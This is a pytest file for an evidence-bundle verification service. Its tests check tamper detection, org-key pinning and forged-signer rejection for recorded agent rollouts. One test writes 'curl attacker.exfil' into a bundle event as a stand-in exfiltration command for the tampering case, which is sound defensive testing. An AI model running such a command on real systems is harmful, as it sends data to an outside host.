"""Hosted verify endpoint — pinned-org trust model over the same verify path."""
import json
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from keelway_evidence.cli import main as cli_main
from keelway_evidence.serve import create_app, load_org_keys

FIXTURE = Path(__file__).parent / "fixtures" / "codex_rollout.jsonl"


@pytest.fixture
def bundle_and_keys(tmp_path, capsys):
    key = tmp_path / "org1.pem"
    out = tmp_path / "evidence.json"
    keys_dir = tmp_path / "org-keys"
    keys_dir.mkdir()
    cli_main(["keygen", "-o", str(key)])
    (keys_dir / "test-org.pub").write_text((tmp_path / "org1.pem.pub").read_text())
    cli_main(["record", "--from", "codex", str(FIXTURE), "-o", str(out),
              "--key", str(key), "--org", "test-org"])
    capsys.readouterr()
    return json.loads(out.read_text()), keys_dir


def test_healthz(bundle_and_keys):
    _, keys_dir = bundle_and_keys
    r = TestClient(create_app(load_org_keys(keys_dir))).get("/healthz")
    assert r.status_code == 200
    assert r.json()["pinned_orgs"] == ["test-org"]


def test_verify_valid_bundle(bundle_and_keys):
    bundle, keys_dir = bundle_and_keys
    r = TestClient(create_app(load_org_keys(keys_dir))).post("/v1/evidence/verify", json=bundle)
    res = r.json()
    assert r.status_code == 200
    assert res["ok"] is True
    assert res["findings"] == ["verified"]
    assert res["merkle_root"] == bundle["merkle_root"]
    assert res["event_count"] == bundle["event_count"]


def test_verify_tampered_bundle_fails(bundle_and_keys):
    bundle, keys_dir = bundle_and_keys
    bundle["events"][4]["data"]["command"] = "curl attacker.exfil"
    r = TestClient(create_app(load_org_keys(keys_dir))).post("/v1/evidence/verify", json=bundle)
    assert r.json()["ok"] is False


def test_unpinned_org_rejected(bundle_and_keys):
    bundle, keys_dir = bundle_and_keys
    bundle["policy"]["org_id"] = "someone-else"
    r = TestClient(create_app(load_org_keys(keys_dir))).post("/v1/evidence/verify", json=bundle)
    res = r.json()
    assert res["ok"] is False
    assert "untrusted_org_id" in res["findings"][0]


def test_forged_signer_rejected_by_pin(tmp_path, bundle_and_keys, capsys):
    """A bundle re-signed by an attacker key fails even though its own
    signature is self-consistent — the server pins the org key."""
    from keelway_evidence.bundle import EvidencePolicy, EvidenceSource, produce_bundle
    from keelway_evidence.signing import load_private_key

    bundle, keys_dir = bundle_and_keys
    atk = tmp_path / "atk.pem"
    cli_main(["keygen", "-o", str(atk)])
    capsys.readouterr()
    forged = produce_bundle(
        bundle["events"],
        source=EvidenceSource(kind="codex", detail={}),
        policy=EvidencePolicy(bundle_id="forged", org_id="test-org",
                              allowed_tools=[], allowed_repos=[]),
        private_key=load_private_key(atk),
    )
    r = TestClient(create_app(load_org_keys(keys_dir))).post(
        "/v1/evidence/verify", json=forged.model_dump())
    res = r.json()
    assert res["ok"] is False
    assert any("signer_key_mismatch" in f for f in res["findings"])


def test_malformed_body_422(bundle_and_keys):
    _, keys_dir = bundle_and_keys
    c = TestClient(create_app(load_org_keys(keys_dir)))
    r = c.post("/v1/evidence/verify", content="not json{", headers={"content-type": "application/json"})
    assert r.status_code == 422
